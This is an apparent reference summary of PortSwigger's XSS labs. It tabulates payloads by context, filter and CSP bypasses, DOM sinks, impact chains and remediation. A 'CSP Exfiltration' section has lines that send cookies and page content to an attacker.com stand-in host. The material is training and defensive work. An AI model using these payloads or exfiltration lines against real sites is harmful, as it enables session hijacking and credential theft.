# Cross-Site Scripting (XSS) — PortSwigger Research Summary

**Source:** PortSwigger Web Security Academy — Cross-Site Scripting (30 labs)
**Accessed:** 2026-12-03
**Classification:** PRIMARY (official training platform with reproducible labs)
**URL:** https://portswigger.net/web-security/cross-site-scripting

---

## Lab Inventory (30 Labs)

| # | Lab Title | Level | Key Technique | Category |
|---|---|---|---|---|
| 1 | Reflected XSS into HTML context with nothing encoded | Apprentice | `<script>alert(1)</script>` | Reflected |
| 2 | Stored XSS into HTML context with nothing encoded | Apprentice | Comment `<script>alert(1)</script>` | Stored |
| 3 | DOM XSS in `document.write` sink using `location.search` | Apprentice | `"><script>alert(1)</script>` | DOM |
| 4 | DOM XSS in `innerHTML` sink using `location.search` | Apprentice | `<img src=x onerror=alert(1)>` | DOM |
| 5 | DOM XSS in jQuery anchor `href` sink using `location.search` | Apprentice | `javascript:alert(document.cookie)` | DOM |
| 6 | DOM XSS in jQuery selector sink using hashchange event | Apprentice | iframe `onload` append `<img>` | DOM |
| 7 | Reflected XSS into attribute with angle brackets HTML-encoded | Practitioner | `"onmouseover="alert(1)` | Reflected |
| 8 | Stored XSS into anchor `href` attribute with double quotes encoded | Practitioner | `javascript:alert(1)` in website field | Stored |
| 9 | Reflected XSS into JavaScript string with angle brackets encoded | Practitioner | `'-alert(1)-'` | Reflected |
| 10 | DOM XSS in `document.write` sink inside `<select>` element | Practitioner | `</option></select><img src=x onerror=alert(1)>` | DOM |
| 11 | DOM XSS in AngularJS expression with brackets/quotes encoded | Practitioner | `{{constructor.constructor('alert(1)')()}}` | DOM/AngularJS |
| 12 | Reflected DOM XSS | Practitioner | `\"-alert(1)}//` (JSON eval) | DOM |
| 13 | Stored DOM XSS | Practitioner | `</p><img src=1 onerror=alert(1)>` (first-only replace) | DOM/Stored |
| 14 | Reflected XSS with most tags/attributes blocked | Practitioner | `<body onresize=print()>` in iframe | Filter Bypass |
| 15 | Reflected XSS with all tags blocked except custom | Practitioner | `<xss id=x onfocus=alert(1) tabindex=1>#x` | Filter Bypass |
| 16 | Reflected XSS with some SVG markup allowed | Practitioner | `<svg><animatetransform onbegin=alert(1)>` | Filter Bypass |
| 17 | Reflected XSS in canonical link tag | Practitioner | `'accesskey='x'onclick='alert(1)` | Filter Bypass |
| 18 | Reflected XSS into JS string with single quote/backslash escaped | Practitioner | `</script><script>alert(1)</script>` | Filter Bypass |
| 19 | Reflected XSS into JS string with brackets/quotes encoded, quotes escaped | Practitioner | `\'-alert(1)//` | Filter Bypass |
| 20 | Stored XSS into `onclick` with brackets/quotes encoded, quotes/backslash escaped | Practitioner | `' -alert(1)- '` | Filter Bypass |
| 21 | Reflected XSS into template literal with all chars escaped | Practitioner | `${alert(1)}` | Template Literal |
| 22 | Exploiting XSS to steal cookies | Practitioner | Stored XSS posts `document.cookie` | Impact/Chain |
| 23 | Exploiting XSS to capture passwords | Practitioner | Autofill capture `<input name=username/password>` | Impact/Chain |
| 24 | Exploiting XSS to bypass CSRF defenses | Practitioner | Stored XSS fetches CSRF token, posts email change | Impact/Chain |
| 25 | Reflected XSS with AngularJS sandbox escape (no strings) | Expert | `toString().constructor.prototype.charAt=[].join...` | Sandbox Escape |
| 26 | Reflected XSS with AngularJS sandbox escape + CSP | Expert | `<input ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>` | Sandbox + CSP |
| 27 | Reflected XSS with event handlers/href blocked | Expert | `<svg><a><animate attributeName=href values=javascript:alert(1)>` | Filter Bypass |
| 28 | Reflected XSS in JS URL with some chars blocked | Expert | `x=x=>{throw/**/onerror=alert,1337},toString=x,window+'',{x:'` | Filter Bypass |
| 29 | Reflected XSS protected by very strict CSP, dangling markup | Expert | `formaction`/`formmethod=get` leaks CSRF token | CSP Bypass |
| 30 | Reflected XSS protected by CSP, with CSP bypass | Practitioner | `?search=<script>alert(1)</script>&token=... 'unsafe-inline'` | CSP Bypass |

**Total: 30 labs confirmed** (Apprentice: ~7, Practitioner: ~15, Expert: ~8)

---

## Technique Taxonomy

### 1. Reflected XSS (Non-Persistent)
| Context | Payload | Notes |
|---|---|---|
| HTML body | `<script>alert(1)</script>` | Basic |
| HTML attribute (double quotes) | `"onmouseover="alert(1)` | Event handler |
| HTML attribute (single quotes) | `'onfocus=alert(1)` | Event handler |
| JavaScript string (double quotes) | `'-alert(1)-'` | String breakout |
| JavaScript string (single quotes) | `\'-alert(1)//` | Quote escape |
| JavaScript string (template literal) | `${alert(1)}` | ES6 template |
| URL parameter | `?search=<script>alert(1)</script>` | Direct reflection |
| Canonical link tag | `'accesskey='x'onclick='alert(1)` | `<link rel="canonical">` |
| Canonical link (encoded) | `?search=\\\"-alert(1)}//` | JSON context |

### 2. Stored XSS (Persistent)
| Vector | Payload | Notes |
|---|---|---|
| Comment body | `<script>alert(1)</script>` | Basic |
| Anchor `href` | `javascript:alert(1)` | Attribute injection |
| Comment (encoded) | `</p><img src=1 onerror=alert(1)>` | First-only replace |
| `onclick` event | `' -alert(1)- '` | Encoded quotes/backslash |
| Website field | `website=javascript:alert(1)` | URL scheme injection |
| Blog comment | `</p><img src=1 onerror=alert(1)>` | First-only replace bypass |
| Profile fields | Various | Persistent across sessions |

### 3. DOM-Based XSS
| Sink | Source | Payload | Notes |
|---|---|---|---|
| `document.write` | `location.search` | `"><script>alert(1)</script>` | Direct write |
| `innerHTML` | `location.search` | `<img src=x onerror=alert(1)>` | HTML parsing |
| jQuery `anchor.href` | `location.search` | `javascript:alert(document.cookie)` | URL scheme |
| jQuery selector | `hashchange` event | iframe `onload` append | Event-based |
| `document.write` in `<select>` | `location.search` | `</option></select><img...>` | Context breakout |
| `innerHTML` | `location.search` | `<img src=x onerror=alert(1)>` | HTML parsing |
| jQuery `anchor.href` | `location.search` | `javascript:alert(document.cookie)` | URL scheme |
| jQuery selector | `hashchange` | iframe `onload` | Event-based |
| AngularJS expression | `location.search` | `{{constructor.constructor('alert(1)')()}}` | Sandbox escape |
| `eval`/`JSON.parse` | `location.search` | `\"-alert(1)}//` | JSON eval |
| `document.write` in `<select>` | `location.search` | `</option></select><img>` | Tag breakout |

### 4. Filter Bypass Techniques
| Filter | Bypass | Payload |
|---|---|---|
| Tags blocked | Event handlers | `<body onresize=print()>` |
| All tags blocked | Custom tags | `<xss id=x onfocus=alert(1) tabindex=1>#x` |
| SVG allowed | `<animatetransform>` | `<svg><animatetransform onbegin=alert(1)>` |
| Canonical link | Accesskey/onclick | `'accesskey='x'onclick='alert(1)` |
| JS string (quotes escaped) | Break string | `</script><script>alert(1)</script>` |
| JS string (backslash escaped) | Comment | `\'-alert(1)//` |
| Template literal | `${...}` | `${alert(1)}` |
| AngularJS sandbox | Prototype pollution | `constructor.constructor('alert(1)')()` |
| CSP + AngularJS | `orderBy` filter | `ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'` |
| Event/href blocked | SVG animate | `<svg><a><animate attributeName=href values=javascript:alert(1)>` |
| JS URL (chars blocked) | Arrow function throw | `x=x=>{throw/**/onerror=alert,1337}...` |
| Strict CSP + dangling markup | `formaction`/`formmethod` | Button submits to exploit server |
| CSP with `unsafe-inline` | Token injection | `?search=<script>alert(1)</script>&token=... 'unsafe-inline'` |

### 5. CSP Bypass Techniques
| CSP Policy | Bypass | Technique |
|---|---|---|
| `script-src 'self'` | JSONP endpoints | `?callback=alert(1)` |
| `script-src 'self'` | AngularJS | `ng-app` + `{{alert(1)}}` |
| `script-src 'self'` | Dangling markup | `<form action="exploit"><input name="csrf">` |
| `script-src 'self' 'unsafe-inline'` | Token injection | `?search=<script>alert(1)</script>&token=X 'unsafe-inline'` |
| Strict CSP | Dangling markup | `<button formaction="exploit" formmethod=get>` |
| `frame-ancestors 'none'` | N/A | Clickjacking not XSS |

### 6. Impact Chains (XSS → Higher Impact)
| Lab | Chain | Impact |
|---|---|---|
| 22 | XSS → Cookie theft → Session hijack | Account takeover |
| 23 | XSS → Autofill capture | Credential theft |
| 24 | XSS → CSRF token fetch → Email change | Account takeover |
| 25 | AngularJS sandbox escape | Sandbox escape → RCE potential |
| 26 | AngularJS + CSP bypass | CSP bypass via AngularJS |
| 29 | Strict CSP → Dangling markup | CSRF token leak → Account actions |
| 30 | CSP → `unsafe-inline` token | CSP bypass via token injection |

### 7. Advanced Contexts
| Context | Technique |
|---|---|
| AngularJS sandbox | `constructor.constructor('alert(1)')()` |
| AngularJS + CSP | `ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'` |
| Template literals | `${alert(1)}` |
| JSON eval | `\"-alert(1)}//` |
| SVG animation | `<svg><animatetransform onbegin=alert(1)>` |
| Custom tags | `<xss id=x onfocus=alert(1) tabindex=1>#x` |
| Canonical link | `accesskey` + `onclick` |
| Template literal (escaped) | `${alert(1)}` with Unicode escapes |
| AngularJS sandbox (no strings) | Prototype pollution: `toString().constructor.prototype.charAt=[].join` |

---

## DOM Sinks and Sources Reference

### Sources (Attacker-Controlled Input)
- `location.search`, `location.hash`, `location.href`
- `document.referrer`, `document.URL`, `document.documentURI`
- `window.name`, `localStorage`, `sessionStorage`
- `postMessage` data, `WebSocket` data
- `Cookie` (via `document.cookie`)

### Sinks (Dangerous Functions)
| Sink | Risk |
|---|---|
| `document.write` / `document.writeln` | Direct HTML injection |
| `innerHTML` / `outerHTML` | HTML parsing |
| `eval()` / `Function()` / `setTimeout()` / `setInterval()` | Code execution |
| `element.innerHTML` / `element.outerHTML` | HTML parsing |
| `element.insertAdjacentHTML()` | HTML parsing |
| `document.domain` = | Domain relaxation |
| `location` / `location.href` / `location.assign()` / `location.replace()` | Navigation |
| `element.src` / `element.href` | Resource loading |
| `WebSocket()` / `XMLHttpRequest.open()` | Network |
| `postMessage()` | Cross-origin messaging |
| `JSON.parse()` / `eval()` on user input | Code execution |
| `element.setAttribute('href', ...)` / `setAttribute('src', ...)` | Attribute injection |
| AngularJS `$eval` / `$interpolate` | Template evaluation |
| jQuery `html()` / `append()` / `prepend()` / `after()` / `before()` | HTML parsing |

---

## CSP Bypass Reference

### Directive Bypasses
| Directive | Bypass | Condition |
|---|---|---|
| `script-src 'self'` | JSONP callback | `?callback=alert(1)` |
| `script-src 'self'` | AngularJS | `ng-app` + `{{alert(1)}}` |
| `script-src 'self'` | Dangling markup | `<form action="..."><input name="csrf">` |
| `script-src 'self' 'unsafe-inline'` | Token reflection | `?token=X 'unsafe-inline'` |
| `script-src 'strict-dynamic'` | Nonce reuse | Steal nonce from another script |
| `object-src 'none'` | N/A | No bypass (blocks plugins) |
| `base-uri 'self'` | Base tag injection | `<base href="https://attacker.com/">` |

### CSP Exfiltration
- `img src="https://attacker.com/log?c=" + document.cookie`
- `fetch("https://attacker.com/log?d=" + btoa(document.body.innerHTML))`
- `navigator.sendBeacon("https://attacker.com/log", document.cookie)`

---

## XSS Impact Chain Reference

| Initial XSS | Chain Step | Final Impact |
|---|---|---|
| Stored XSS | Steal session cookie → Session hijack | Account takeover |
| Reflected XSS | Phishing link → Victim clicks → Cookie theft | Account takeover |
| Stored XSS | Autofill capture → Credential harvest | Credential theft |
| Stored XSS | Fetch CSRF token → POST state change | Email/password change |
| DOM XSS | AngularJS sandbox escape → Template injection | RCE potential |
| Reflected XSS | CSP bypass via AngularJS | Full XSS despite CSP |
| Strict CSP | Dangling markup → CSRF token leak | State-changing actions |
| CSP with `unsafe-inline` | Token reflection in CSP | Full XSS |

---

## Detection Methodology

### Automated
1. **Crawler** — Identify all input parameters (query, body, headers, cookies)
2. **Payload injection** — Inject `<script>alert(1)</script>`, `<img src=x onerror=alert(1)>`
3. **DOM analysis** — Check for `location.search`/`hash` flows to sinks
4. **CSP analysis** — Parse CSP header, identify bypasses

### Manual
1. **Context identification** — HTML, attribute, JS string, URL, CSS, DOM
2. **Filter mapping** — Test which tags/attributes/events are blocked
3. **Sink tracing** — Trace `location.search`/`hash` to `document.write`, `innerHTML`, `eval`
4. **CSP parsing** — Identify `script-src`, `object-src`, `base-uri`, `frame-ancestors`

---

## Exploitation Methodology

### Phase 1: Discovery
1. Enumerate all input vectors (query, body, headers, cookies, DOM sources)
2. Inject benign payload `<test>` to confirm reflection
3. Identify reflection context (HTML, attribute, JS, URL, CSS, DOM)

### Phase 2: Context Analysis
1. Determine encoding/blocking (HTML entities, tag stripping, attribute filtering)
2. Identify CSP policy via `Content-Security-Policy` header
3. Map DOM sinks reachable from controllable sources

### Phase 3: Exploitation
1. **Context-appropriate payload** — Match payload to context
2. **Filter bypass** — Apply technique matching filter
3. **CSP bypass** — Apply CSP-specific bypass
4. **Impact demonstration** — Cookie theft, CSRF token fetch, password capture

### Phase 3: Validation
1. Confirm payload execution (alert, console.log, network request)
2. Capture screenshot/request-response evidence
3. Test in different browsers (Chrome, Firefox, Safari)

---

## Validation Criteria

| Test | Pass Criteria |
|---|---|
| Reflected XSS | Payload executes in victim browser on crafted link visit |
| Stored XSS | Payload executes when victim visits affected page |
| DOM XSS | Payload executes via DOM manipulation without server round-trip |
| CSP Bypass | Payload executes despite restrictive CSP |
| Filter Bypass | Payload executes despite input filtering |
| Impact Chain | Cookie theft / CSRF token capture / Credential capture demonstrated |

---

## False Positive Reduction

| Scenario | Not a Vulnerability |
|---|---|
| Payload causes JS error | Syntax error, not execution |
| Blocked by CSP | No execution, CSP report only |
| Requires user interaction beyond scope | `onfocus` requiring tab, `onclick` requiring click |
| Payload in non-executable context | Inside comment, string not evaluated |
| AngularJS sandbox escape in non-Angular app | Not applicable |

---

## Attack Chains

| Chain | Initial | Intermediate | Final Impact |
|---|---|---|---|
| XSS → Cookie Theft | Stored/Reflected XSS | `document.cookie` exfiltration | Session hijack |
| XSS → Credential Capture | Stored XSS | Autofill `<input name=username/password>` | Credential theft |
| XSS → CSRF Bypass | Stored XSS | Fetch CSRF token → POST state change | Email/password change |
| XSS → AngularJS Escape | XSS in AngularJS app | Sandbox escape → Template injection | RCE potential |
| XSS → CSP Bypass | XSS + CSP | AngularJS/dangling markup bypass | Full XSS despite CSP |
| XSS → Dangling Markup | Reflected XSS + strict CSP | `formaction`/`formmethod` leak | CSRF token leak → State change |
| DOM XSS → RCE | DOM XSS in Electron/Node.js | `require('child_process')` | RCE |

---

## Remediation

| Layer | Control |
|---|---|
| **Output Encoding** | Context-aware encoding (HTML, attribute, JS, CSS, URL) |
| **CSP** | Strict `script-src 'self'` + `object-src 'none'` + `base-uri 'self'` |
| **Input Validation** | Allowlist for expected formats |
| **DOM Safety** | Avoid `innerHTML`/`document.write`; use `textContent`, `createElement` |
| **Framework** | Use React/Vue/Angular auto-escaping; avoid `dangerouslySetInnerHTML` |
| **Cookies** | `HttpOnly`, `Secure`, `SameSite=Strict` |
| **Headers** | `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY` |

---

## References

1. PortSwigger Web Security Academy — XSS (30 labs) — https://portswigger.net/web-security/cross-site-scripting
2. OWASP XSS Prevention Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
3. OWASP DOM Based XSS Prevention Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html
4. CSP Reference — https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP
5. AngularJS Sandbox Escape — https://github.com/angular/angular.js/wiki/Expression-Sandbox
6. CSP Bypass Techniques — https://github.com/We5ter/CSP-Bypass

---

## Evidence Gap Analysis

| Area | Covered | Gap |
|---|---|---|
| Reflected XSS | ✅ 7 labs | — |
| Stored XSS | ✅ 3 labs | — |
| DOM XSS | ✅ 10 labs | — |
| Filter Bypass | ✅ 12 labs | — |
| CSP Bypass | ✅ 3 labs | More techniques |
| AngularJS Sandbox | ✅ 3 labs | — |
| Impact Chains | ✅ 4 labs | More chains |
| Mutation XSS | ❌ 0 labs | Need research |
| mXSS | ❌ 0 labs | Need research |
| XS-Leaks | ❌ 0 labs | Need research |
| WebSocket XSS | ❌ 0 labs | Need research |
| PostMessage XSS | ❌ 0 labs | Need research |

---

## Next Steps for Skill Enhancement

1. Add `references/portswigger-xss-labs.md` with full lab walkthroughs
2. Add `payloads/xss-payloads.md` categorized by context/filter/CSP
3. Add `methodology/xss-testing-methodology.md` with step-by-step workflow
4. Add `chains/xss-chains.md` with documented impact chains
5. Add `payloads/csp-bypass-payloads.md` for CSP evasion
6. Create `tests/xss-test-cases.md` with positive/negative test cases
6. Link HackerOne disclosed XSS reports for real-world evidence
